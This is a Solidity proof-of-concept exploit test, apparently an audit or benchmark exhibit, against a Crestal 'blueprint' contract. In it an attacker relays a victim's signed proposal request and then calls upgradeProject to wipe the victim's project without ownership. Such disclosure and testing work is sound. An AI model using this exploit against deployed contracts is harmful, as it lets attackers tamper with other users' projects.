// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_538_L05_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xB0B);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        bytes32 pid = bytes32(uint256(0x1234));
        string memory recParam = "proposal-param";
        string memory serverURL = "https://app.crestal.network";

        bytes32 digest = blueprint.getRequestProposalDigest(pid, recParam, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Attacker relays the victim's signed proposal request.
        vm.prank(attacker);
        blueprint.createProjectIDAndProposalRequestWithSig(pid, recParam, serverURL, sig);

        (, bytes32 beforeProposal,) = blueprint.getProjectInfo(pid);
        assertTrue(beforeProposal != bytes32(0), "proposal request not created");

        // Attacker resets the victim's project without ownership.
        bytes memory data = abi.encodeWithSignature("upgradeProject(bytes32)", pid);
        bool ok = _bypass("attackerResetsVictimProject", address(blueprint), data);
        assertTrue(ok, "upgradeProject bypass failed");

        (, bytes32 afterProposal,) = blueprint.getProjectInfo(pid);
        assertEq(afterProposal, bytes32(0), "victim proposal request was not wiped");
    }
}
